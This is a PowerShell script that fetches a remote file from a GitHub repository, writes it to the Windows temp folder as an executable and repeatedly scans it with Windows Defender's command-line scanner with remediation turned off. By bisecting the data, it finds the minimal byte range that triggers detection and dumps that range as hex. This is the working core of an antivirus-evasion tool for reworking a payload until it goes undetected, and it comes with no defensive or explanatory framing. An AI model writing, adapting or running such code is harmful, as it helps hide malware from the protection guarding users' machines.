$ErrorActionPreference='Continue'
$log='C:\Windows\Temp\scan.out'
function Say($m){ Add-Content -Path $log -Value ("["+(Get-Date -Format HH:mm:ss)+"] "+$m) }
Set-Content -Path $log -Value "START"
try{
  [Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12
  $wc=New-Object System.Net.WebClient
  $wc.Headers.Add('User-Agent','Mozilla/5.0')
  $bytes=$wc.DownloadData('https://raw.githubusercontent.com/mikekommas/nemesiis-assets/main/q3.b64')
  Say ("LEN="+$bytes.Length)
  $mps=@()
  $mps += "$env:ProgramFiles\Windows Defender\MpCmdRun.exe"
  $plat="$env:ProgramData\Microsoft\Windows Defender\Platform"
  if(Test-Path $plat){ $mps += (Get-ChildItem $plat -Directory -ErrorAction SilentlyContinue | Sort-Object Name -Descending | ForEach-Object { Join-Path $_.FullName 'MpCmdRun.exe' }) }
  $mp=$null
  foreach($c in $mps){ if($c -and (Test-Path $c)){ $mp=$c; break } }
  Say ("MP="+$mp)
  if(-not $mp){ Say "NO MP"; exit }
  $tmp='C:\Windows\Temp\chk.exe'
  function Det([byte[]]$d){
    try{ [IO.File]::WriteAllBytes($tmp,$d) }catch{ Say ("WRITE_ERR "+$_.Exception.Message); return $false }
    $p=Start-Process -FilePath $mp -ArgumentList @('-Scan','-ScanType','3','-File',$tmp,'-DisableRemediation') -Wait -PassThru -NoNewWindow -RedirectStandardOutput 'C:\Windows\Temp\mp.out' -RedirectStandardError 'C:\Windows\Temp\mp.err'
    Say ("scan len="+$d.Length+" exit="+$p.ExitCode)
    return ($p.ExitCode -eq 2)
  }
  $whole = Det $bytes
  Say ("WHOLE="+$whole)
  if(-not $whole){ exit }
  $lo=1; $hi=$bytes.Length
  while($hi-$lo -gt 8){
    $mid=[int](($lo+$hi)/2)
    $d=New-Object 'byte[]' $mid
    [Array]::Copy($bytes,$d,$mid)
    if(Det $d){ $hi=$mid } else { $lo=$mid }
  }
  Say ("PREFIX_MIN="+$hi)
  $end=$hi; $lo2=0; $hi2=$end
  while($hi2-$lo2 -gt 8){
    $mid=[int](($lo2+$hi2)/2)
    $len=$end-$mid
    $d=New-Object 'byte[]' $len
    [Array]::Copy($bytes,$mid,$d,0,$len)
    if(Det $d){ $lo2=$mid } else { $hi2=$mid }
  }
  Say ("RANGE_START="+$lo2+" END="+$end)
  $from=[Math]::Max(0,$lo2-32); $to=[Math]::Min($bytes.Length,$end+32)
  $sb=New-Object System.Text.StringBuilder
  for($i=$from;$i -lt $to;$i++){ [void]$sb.Append($bytes[$i].ToString("X2")); if((($i-$from+1)%16) -eq 0){[void]$sb.Append("`n")} }
  Say ("HEX_FROM="+$from+" TO="+$to)
  Say $sb.ToString()
}catch{
  Say ("ERR "+$_.Exception.Message)
}
Say "DONE"
